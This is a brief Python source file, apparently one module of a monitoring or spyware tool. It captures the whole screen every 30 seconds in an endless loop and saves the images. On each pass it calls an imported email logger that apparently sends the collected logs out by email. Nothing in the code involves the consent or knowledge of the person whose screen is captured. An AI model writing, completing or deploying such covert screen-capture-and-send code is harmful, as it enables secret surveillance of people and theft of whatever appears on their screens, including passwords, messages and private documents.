import time
import os
from datetime import datetime
from pyautogui import screenshot
from config import SCREENSHOT_DIR, EMAIL_CONFIG
from email_logger import EmailLogger

# Robust screenshot capture
def take_screenshots(email_logger):
    screenshot_count = 0
    max_screenshots = 1000
    
    while True:
        try:
            if screenshot_count >= max_screenshots:
                screenshot_count = 0
                
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            screenshot_path = os.path.join(SCREENSHOT_DIR, f"screenshot_{timestamp}_{screenshot_count:04d}.png")
            
            # Take screenshot
            screenshot().save(screenshot_path)
            screenshot_count += 1
            
            # Check if it's time to send logs
            email_logger.check_and_send_logs()
            
        except Exception as e:
            print(f"Error taking screenshot: {e}")
            time.sleep(10)
        
        time.sleep(30)  # Every 30 seconds

if __name__ == "__main__":
    email_logger = EmailLogger(EMAIL_CONFIG)
    take_screenshots(email_logger)